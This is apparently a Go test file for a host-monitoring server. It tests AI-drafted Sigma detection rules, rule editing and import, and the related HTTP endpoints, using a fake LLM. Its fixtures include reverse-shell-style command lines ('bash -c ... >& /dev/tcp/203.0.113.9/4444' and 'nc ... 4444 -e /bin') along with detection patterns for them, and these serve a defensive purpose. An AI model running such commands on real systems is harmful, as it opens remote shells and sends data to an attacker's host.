package server

import (
	"bytes"
	"context"
	"database/sql"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"boitenoire/internal/proto"
	"boitenoire/internal/sigma"
)

// fakeLLM plays llama.cpp: it returns these answers one after the other, then the last one.
func fakeLLM(t *testing.T, answers ...string) (*AI, *[]string) {
	t.Helper()
	var asked []string
	h := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		if r.URL.Path != "/v1/chat/completions" || r.Header.Get("Authorization") != "Bearer key" {
			t.Errorf("unexpected request: %s %v", r.URL, r.Header)
		}
		a := answers[min(len(asked), len(answers)-1)]
		asked = append(asked, string(b))
		json.NewEncoder(w).Encode(map[string]any{"choices": []any{map[string]any{"finish_reason": "stop", "message": message{"assistant", a}}}})
	}))
	t.Cleanup(h.Close)
	ai, err := NewAI(h.URL, "trial", "key", 5*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	return ai, &asked
}

func attack(t *testing.T) *Store {
	t.Helper()
	s, _ := newStore(t, "a")
	b := batch("1", "m")
	b.SentAt = t0 + 60000
	b.Procs = []proto.Proc{
		{ID: 1, PID: 1, Exe: "/usr/sbin/nginx", Cmd: "nginx", User: "www", Start: t0, Exec: true},
		{ID: 2, PID: 2, Parent: 1, Exe: "/bin/bash", Cmd: `bash -c 'ls *.txt >& /dev/tcp/203.0.113.9/4444'`, User: "www", Start: t0 + 1, End: t0 + 10, Exec: true},
		{ID: 3, PID: 3, Parent: 2, Exe: "/bin/bash", Cmd: `bash -c 'ls a.txt >& /dev/tcp/198.51.100.1/1'`, User: "www", Start: t0 + 2, End: t0 + 10, Exec: true},
		{ID: 4, PID: 4, Parent: 2, Exe: "/bin/bash", Cmd: "bash", Start: t0 + 2, End: t0 + 10},
	}
	b.Conns = []proto.Conn{
		{ID: 1, Proto: "tcp", LAddr: "10.0.0.5", LPort: 5000, RAddr: "203.0.113.9", RPort: 4444, Proc: 2, Start: t0 + 2},
		{ID: 2, Proto: "tcp", LAddr: "10.0.0.5", LPort: 5001, RAddr: "203.0.113.9", RPort: 4444, Proc: 2, Start: t0 + 3},
	}
	ingest(t, s, 1, b)
	return s
}

const goodDraft = `{"title":"Shell: \"remote\"\ncondition: x","description":"d","conditions":[
 {"field":"Image","comparison":"ends_with","values":["/bash"]},
 {"field":"CommandLine","comparison":"contains","values":["ls *.txt"]},
 {"field":"CommandLine","comparison":"contains","values":["/dev/tcp/","/dev/udp/"]}],
 "severity":"high","attack":["attack.t1059.004","T1059: whatever"],"false_positives":[]}`

func TestDraftFromProcess(t *testing.T) {
	s := attack(t)
	o := Origin{Host: 1, Proc: 2}
	l, err := s.line(context.Background(), o)
	if err != nil {
		t.Fatal(err)
	}
	wrong := strings.Replace(goodDraft, "/bash", "/zsh", 1)
	ai, asked := fakeLLM(t, "<think>{hmm}</think>```json\n"+wrong+"\n```", goodDraft)
	src, err := ai.Draft(context.Background(), l)
	if err != nil {
		t.Fatal(err)
	}
	if len(*asked) != 2 || !strings.Contains((*asked)[1], "Image ends_with /zsh") {
		t.Errorf("the false condition was not reported to the model: %d requests", len(*asked))
	}
	r, err := sigma.Parse([]byte(src))
	if err != nil || r.Support != sigma.Full || r.Level != "high" || r.Title != `Shell: "remote" condition: x` || len(r.Tags) != 1 {
		t.Fatalf("%v %+v\n%s", err, r, src)
	}
	// The asterisk in the command is text: a.txt must not match.
	c, err := s.CheckDraft(context.Background(), src, o, t0-1000, t0+60000)
	if err != nil || !c.Match || c.Others != 0 {
		t.Errorf("%v %+v", err, c)
	}
	c, _ = s.CheckDraft(context.Background(), strings.Replace(src, `ls \*.txt`, "ls *.txt", 1), o, t0-1000, t0+60000)
	if !c.Match || c.Others != 1 || c.Procs[0].ID != 3 {
		t.Errorf("with a wildcard: %+v", c)
	}
	if c, _ = s.CheckDraft(context.Background(), windowsRule, o, t0, t0+1); c.Error == "" {
		t.Error("Windows rule accepted")
	}
	if c, _ = s.CheckDraft(context.Background(), portRule, o, t0, t0+1); c.Error != "" || c.Match {
		t.Errorf("network rule on a program: %+v", c)
	}
}

func TestDraftFromConnection(t *testing.T) {
	s := attack(t)
	o := Origin{Host: 1, Proc: 2, Conn: 1}
	l, err := s.line(context.Background(), o)
	if err != nil {
		t.Fatal(err)
	}
	ai, asked := fakeLLM(t, `{"title":"t","description":"d","conditions":[{"field":"DestinationPort","comparison":"equals","values":["4444"]},{"field":"Initiated","comparison":"equals","values":["true"]}],"severity":"low","attack":[],"false_positives":["x"]}`)
	src, err := ai.Draft(context.Background(), l)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains((*asked)[0], "SourcePort") {
		t.Error("the source port, which changes every time, is offered to the model")
	}
	c, err := s.CheckDraft(context.Background(), src, o, t0-1000, t0+60000)
	if err != nil || !c.Match || c.Others != 1 || c.Conns[0].ID != 2 {
		t.Errorf("%v %+v\n%s", err, c, src)
	}
}

func TestSaveDraft(t *testing.T) {
	s, _ := newStore(t)
	importAll(t, s, shellRule)
	id, err := s.SaveDraft(portRule, "trial")
	if err != nil {
		t.Fatal(err)
	}
	l, _ := s.SigmaRules(context.Background())
	if len(l) != 2 || l[0].ID != id || l[0].Made != "trial" || l[1].Made != "" {
		t.Errorf("%+v", l)
	}
	for _, src := range []string{strings.Replace(shellRule, "nginx", "other", 1), "title: x", portRule + "---\n" + shellRule} {
		if _, err := s.SaveDraft(src, "trial"); err == nil {
			t.Errorf("saved:\n%s", src)
		}
	}
	if src, _ := s.SigmaSource(context.Background(), l[1].ID); src != shellRule {
		t.Error("an imported rule was replaced")
	}
}

func TestDraftHTTP(t *testing.T) {
	s := attack(t)
	if err := s.SetPassword("some password"); err != nil {
		t.Fatal(err)
	}
	var h http.Handler
	cookie := "x"
	do := func(method, path, body string) (int, map[string]any) {
		r := httptest.NewRequest(method, path, strings.NewReader(body))
		r.AddCookie(&http.Cookie{Name: cookieName, Value: cookie})
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		if c := w.Result().Cookies(); len(c) > 0 {
			cookie = c[0].Value
		}
		var m map[string]any
		json.NewDecoder(bytes.NewReader(w.Body.Bytes())).Decode(&m)
		return w.Code, m
	}
	login := func() { do("POST", "/api/login", `{"password":"some password"}`) }

	h = (&Server{Store: s}).Handler()
	login()
	if c, _ := do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`); c == 200 {
		t.Error("drafting possible without AI")
	}
	if _, m := do("GET", "/api/hosts", ""); m["ai"] != "" {
		t.Errorf("AI advertised: %v", m["ai"])
	}

	// Editing a rule does not require AI.
	importAll(t, s, portRule)
	edit, _ := json.Marshal(map[string]any{"rule": ruleIDs(t, s)[0], "source": portRule + "level: low\n"})
	if c, m := do("POST", "/api/sigma/save", string(edit)); c != 200 {
		t.Errorf("edit: %d %v", c, m)
	}
	if c, m := do("POST", "/api/sigma/check", `{"host":1,"from":1,"to":2,"source":"title: x"}`); c != 200 || m["error"] == "" {
		t.Errorf("check: %d %v", c, m)
	}
	if c, _ := do("POST", "/api/sigma/save", `{"source":"title: x"}`); c != 400 {
		t.Errorf("new rule without AI: %d", c)
	}

	ai, _ := fakeLLM(t, goodDraft)
	h, cookie = (&Server{Store: s, AI: ai}).Handler(), "x"
	for _, p := range [][2]string{{"POST", "draft"}, {"GET", "draft"}, {"POST", "draft/cancel"}, {"POST", "check"}, {"POST", "save"}} {
		if c, _ := do(p[0], "/api/sigma/"+p[1], "{}"); c != 401 {
			t.Errorf("%s without a session: %d", p[1], c)
		}
	}
	login()
	if c, _ := do("POST", "/api/sigma/draft", `{"host":1,"proc":4}`); c != 404 {
		t.Errorf("rule from a fork: %d", c)
	}
	wait := func(id any) map[string]any {
		for range 100 {
			if _, m := do("GET", "/api/sigma/draft?id="+id.(string), ""); m["done"] == true {
				return m
			}
			time.Sleep(20 * time.Millisecond)
		}
		t.Fatal("drafting never ends")
		return nil
	}
	_, m := do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`)
	if m = wait(m["id"]); m["error"] != "" || !strings.Contains(m["source"].(string), "CommandLine|contains") {
		t.Errorf("%v", m)
	}
	body, _ := json.Marshal(map[string]any{"source": m["source"]})
	if c, m := do("POST", "/api/sigma/save", string(body)); c != 200 || m["id"] == nil {
		t.Errorf("save: %d %v", c, m)
	}
	if c, _ := do("POST", "/api/sigma/save", string(body)); c != 400 {
		t.Errorf("saved twice: %d", c)
	}

	// Model unreachable, then too slow.
	ai.url = "http://127.0.0.1:1/v1/chat/completions"
	_, m = do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`)
	if m = wait(m["id"]); !strings.Contains(m["error"].(string), "unreachable") {
		t.Errorf("%v", m)
	}
	stuck := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { io.ReadAll(r.Body); <-r.Context().Done() }))
	defer stuck.Close()
	ai.url, ai.wait = stuck.URL, 50*time.Millisecond
	_, m = do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`)
	if m = wait(m["id"]); !strings.Contains(m["error"].(string), "BN_AI_TIMEOUT") {
		t.Errorf("%v", m)
	}
	ai.wait = time.Minute
	_, m = do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`)
	id := m["id"].(string)
	do("POST", "/api/sigma/draft/cancel", `{"id":"`+id+`"}`)
	if m = wait(id); m["error"] == "" {
		t.Error("drafting cancelled but still there")
	}
}

func TestNewAI(t *testing.T) {
	for in, want := range map[string]string{
		"http://127.0.0.1:8080":                "http://127.0.0.1:8080/v1/chat/completions",
		"http://127.0.0.1:8080/":               "http://127.0.0.1:8080/v1/chat/completions",
		"http://h/v1/":                         "http://h/v1/chat/completions",
		"https://h/llm/v1/chat/completions":    "https://h/llm/v1/chat/completions",
		"127.0.0.1:8080":                       "",
		"http://127.0.0.1:8080      # comment": "",
	} {
		a, err := NewAI(in, "", "", time.Minute)
		if want == "" && err == nil || want != "" && (err != nil || a.url != want) {
			t.Errorf("%q: %+v %v", in, a, err)
		}
	}
	if a, err := NewAI("", "x", "", 0); a != nil || err != nil || a.name() != "" {
		t.Error("with no URL, there must be no AI")
	}
}

// A database older than rules created here must open, and keep its rules.
func TestOldRulesTable(t *testing.T) {
	dir := t.TempDir()
	db, err := sql.Open("sqlite", filepath.Join(dir, "boitenoire.db"))
	if err != nil {
		t.Fatal(err)
	}
	if _, err := db.Exec(`CREATE TABLE sigma_rules(id INTEGER PRIMARY KEY AUTOINCREMENT, uid TEXT NOT NULL UNIQUE, src TEXT NOT NULL, imported INTEGER NOT NULL);
		INSERT INTO sigma_rules(uid, src, imported) VALUES('a', ?, 1)`, shellRule); err != nil {
		t.Fatal(err)
	}
	db.Close()
	for range 2 {
		s, err := OpenStore(dir)
		if err != nil {
			t.Fatal(err)
		}
		if l, err := s.SigmaRules(context.Background()); err != nil || len(l) != 1 || l[0].Made != "" {
			t.Errorf("%v %+v", err, l)
		}
		s.Close()
	}
}

func TestWithoutIP(t *testing.T) {
	for in, want := range map[string]string{
		"/dev/tcp/203.0.113.9/4444":   "/dev/tcp/",
		"nc 203.0.113.9 4444 -e /bin": " 4444 -e /bin",
		"203.0.113.9":                 "203.0.113.9",
		"python3.11 -m http":          "python3.11 -m http",
	} {
		if got := withoutIP(in); got != want {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
}

func TestEditRule(t *testing.T) {
	s := attack(t)
	importAll(t, s, shellRule, portRule, fileRule)
	l, _ := s.SigmaRules(context.Background())
	id := map[string]int64{}
	for _, r := range l {
		id[r.Title] = r.ID
	}
	shell, port := id["Shell launched by a web server"], id["Port 4444"]
	mine := strings.Replace(shellRule, "level: high", "level: low", 1)
	if err := s.EditRule(shell, mine); err != nil {
		t.Fatal(err)
	}
	// portRule has no id: changing its title must not duplicate it on import.
	if err := s.EditRule(port, strings.Replace(portRule, "Port 4444", "Suspicious port", 1)); err != nil {
		t.Fatal(err)
	}
	for name, src := range map[string]string{"invalid": "title: x", "identifier taken": strings.Replace(mine, "AAAA", "ffff", 1)} {
		if err := s.EditRule(shell, src); !errors.As(err, new(errDraft)) {
			t.Errorf("%s: %v", name, err)
		}
	}
	if err := s.EditRule(99, mine); !errors.As(err, new(errDraft)) {
		t.Errorf("unknown rule: %v", err)
	}
	if r := importAll(t, s, shellRule, portRule, fileRule+"level: low\n"); r.Kept != 2 || r.Updated != 1 || r.Added != 0 {
		t.Errorf("reimport: %+v", r)
	}
	if src, _ := s.SigmaSource(context.Background(), shell); src != mine {
		t.Error("the edit was lost on import")
	}

	// A rule made here has no other publisher: an import replaces it.
	own := strings.Replace(shellRule, "AAAA", "bbbb", 1)
	n, err := s.SaveDraft(own, "trial")
	if err != nil {
		t.Fatal(err)
	}
	if err := s.EditRule(n, own+"status: test\n"); err != nil {
		t.Fatal(err)
	}
	if r := importAll(t, s, own); r.Updated != 1 {
		t.Errorf("import of a rule created here: %+v", r)
	}
	for _, r := range ruleList(t, s) {
		if r.ID == n && (r.Made != "trial" || r.Edited != "") || r.ID == shell && r.Edited == "" {
			t.Errorf("%+v", r)
		}
	}

	// With no source event, everything is counted; with no machine, nothing.
	any := strings.Replace(portRule, "Image|endswith: /nc", "Image|endswith: /bash", 1)
	c, err := s.CheckDraft(context.Background(), any, Origin{Host: 1}, t0-1000, t0+60000)
	if err != nil || c.Others != 2 || c.Match {
		t.Errorf("%v %+v", err, c)
	}
	if c, err = s.CheckDraft(context.Background(), any, Origin{}, t0-1000, t0+60000); err != nil || c.Others != 0 || c.Support != "full" {
		t.Errorf("%v %+v", err, c)
	}
}

func ruleList(t *testing.T, s *Store) []SigmaRule {
	t.Helper()
	l, err := s.SigmaRules(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	return l
}
